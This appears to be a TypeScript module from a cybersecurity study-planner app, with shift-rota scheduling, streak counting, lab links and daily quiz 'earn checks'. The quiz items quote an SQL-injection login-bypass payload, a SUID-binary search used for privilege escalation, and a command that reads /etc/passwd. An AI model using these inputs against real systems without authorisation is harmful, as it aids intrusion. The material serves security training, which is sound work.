  {t:"Deep session — HTB Starting Point machine", b:"One Hack The Box Starting Point machine end to end — enumerate, exploit, write it up in your notes like a mini report. Tier 0 first: Meow, Fawn, Dancing, Redeemer.", tab:"labs", label:"Open the Labs tab"},
  {t:"Deep session — quiz marathon", b:"Both quiz rounds back to back in the Certificate Quiz tab (v23, then Practice Round 24), then re-read the explanations for anything missed.", tab:"cert-quiz", label:"Open the Certificate Quiz"}
];


/* ---------- Lab links per library entry / OWASP row / command ---------- */

export function labsFor(e: Entry): LabLink[] {
  for (const [re, labs] of TITLE_LABS) {
    if (re.test(e.title)) return labs;
  }
  return CAT_LABS[e.cat] ?? [];
}

export function owaspLabs(id: string): LabLink[] {
  return OWASP_LABS[id] ?? [];
}

export function cmdLabs(title: string): LabLink[] {
  for (const [re, labs] of CMD_LABS) {
    if (re.test(title)) return labs;
  }
  return [];
}

/* ---------- Rota & today's task ---------- */

export type Shift = "D" | "N" | "OFF";

export function dateKey(d: Date): string {
  const m = d.getMonth() + 1;
  const day = d.getDate();
  return `${d.getFullYear()}-${m < 10 ? "0" : ""}${m}-${day < 10 ? "0" : ""}${day}`;
}

export function shiftFor(key: string): Shift {
  for (const [start, type, days] of ROTA) {
    const [y = 1970, mo = 1, da = 1] = start.split("-").map(Number);
    const s = new Date(y, mo - 1, da);
    for (let j = 0; j < days; j++) {
      if (dateKey(s) === key) return type as Shift;
      s.setDate(s.getDate() + 1);
    }
  }
  return "OFF";
}

export interface TaskInfo {
  kind: string;
  task: StudyTask;
  when: string;
}

export function taskFor(key: string, shift: Shift): TaskInfo {
  const d = new Date(`${key}T12:00:00`);
  const start = new Date(d.getFullYear(), 0, 0);
  const doy = Math.floor((d.getTime() - start.getTime()) / 86400000);
  if (shift === "OFF") {
    return {
      kind: "Deep session · off day",
      task: DEEP_TASKS[doy % DEEP_TASKS.length] as StudyTask,
      when: "Example: nudge in the morning · check-in in the evening if it's not done",
    };
  }
  if (shift === "N") {
    return {
      kind: "Light touch · night shift",
      task: LIGHT_TASKS[doy % LIGHT_TASKS.length] as StudyTask,
      when: "Example: nudge in the afternoon · last check-in before the shift starts — a night day ends when your shift starts",
    };
  }
  return {
    kind: "Light touch · day shift",
    task: LIGHT_TASKS[doy % LIGHT_TASKS.length] as StudyTask,
    when: "Example: nudge after your shift · check-in in the evening if it's not done",
  };
}

/* ---------- Earn checks ----------
   One topic question per non-quiz task, one attempt per day. The
   client holds the question and options; the correct index lives only
   on the server, which grades the attempt. Quiz-based tasks return
   null — their earn path is finishing a quiz round. */

export interface EarnCheck {
  id: string;
  q: string;
  options: string[];
  explain: string;
}

const EARN_CHECKS_BY_PATTERN: [RegExp, EarnCheck][] = [
  [
    /ports drill/i,
    {
      id: "ports",
      q: "After the drill, prove it: which pairing is correct?",
      options: [
        "SSH 22 · RDP 3389 · SMB 445 · Redis 6379",
        "SSH 3389 · RDP 22 · SMB 6379 · Redis 445",
        "SSH 22 · RDP 445 · SMB 3389 · Redis 53",
        "SSH 443 · RDP 3389 · SMB 22 · Redis 6379",
      ],
      explain:
        "SSH is TCP 22 (encrypted CLI), RDP is TCP 3389 (Windows desktop), SMB is 445, Redis is 6379.",
    },
  ],
  [
    /key-topic drill/i,
    {
      id: "availability",
      q: "Prove it stuck: a DDoS flood takes a shop offline for six hours. No data is read or changed. What is hit?",
      options: ["Availability", "Confidentiality", "Integrity", "Non-repudiation"],
      explain:
        "Availability — the service is unreachable. Nothing was disclosed (Confidentiality) or altered (Integrity).",
    },
  ],
  [
    /one Bandit level/i,
    {
      id: "bandit",
      q: "After your Bandit level, prove it: which command shows usernames and login shells (fields 1 and 7) from /etc/passwd?",
      options: [
        "cut -d ':' -f 1,7 /etc/passwd",
        "grep -f 1,7 /etc/passwd",
        "head -n 1,7 /etc/passwd",
        "cut -d ',' -f 7 /etc/passwd",
      ],
      explain:
        "cut extracts fields (-f 1,7) using the delimiter (-d ':') — a Bandit and Course 4 staple.",
    },
  ],
  [
    /Bandit run/i,
    {
      id: "banditrun",
      q: "After your Bandit run, prove it: which command lists SUID binaries — a first Linux privilege-escalation check?",
      options: [
        "find / -perm -4000 -type f 2>/dev/null",
        "ls -la /usr/bin",
        "chmod 4000 /bin/bash",
        "find / -name '*.suid'",
      ],
      explain:
        "find with -perm -4000 lists files with the SUID bit set; cross-check anything unusual against GTFOBins.",
    },
  ],
  [
    /PortSwigger lab set/i,
    {
      id: "portswigger",
      q: "After your PortSwigger set, prove it: in a login form, what does the SQLi payload ' OR '1'='1 typically do?",
      options: [
        "Makes the WHERE clause always true, bypassing the password check",
        "Encrypts the password field",
        "Deletes the users table",
        "Forces an HTTPS redirect",
      ],
      explain:
        "'1'='1' is always true, so the query matches a user row without knowing the password — the classic authentication-bypass SQLi.",
    },
  ],
  [
    /HTB Starting Point/i,
    {
      id: "htb",
      q: "After your machine, prove it: HTB's Starting Point machine Redeemer targets which service?",
      options: [
        "Redis on 6379, often unauthenticated",
        "RDP on 3389",
        "MSSQL on 1433",
        "FTP on 21",
      ],
      explain:
        "Redeemer is the Redis machine — an unauthenticated Redis instance you can query and write to. Explosion is the RDP one.",
    },
  ],
];

export function earnCheckFor(task: StudyTask): EarnCheck | null {
  for (const [re, check] of EARN_CHECKS_BY_PATTERN) {
    if (re.test(task.t)) return check;
  }
  return null;
}

/* ---------- Streak maths (over the saved earned days) ---------- */

export interface StreakInfo {
  streak: number;
  best: number;
  total14: number;
}

export function calcStreak(done: ReadonlySet<string>, today: Date): StreakInfo {
  let run = 0;
  let best = 0;
  let total14 = 0;
  const todayK = dateKey(today);
  for (let i = 59; i >= 0; i--) {
    const d = new Date(today);
    d.setDate(d.getDate() - i);
    const k = dateKey(d);
    if (done.has(k)) {
      run++;
      if (run > best) best = run;
    } else if (k !== todayK) {
      run = 0;
    }
    if (i < 14 && done.has(k)) total14++;
  }
  return { streak: run, best, total14 };
}
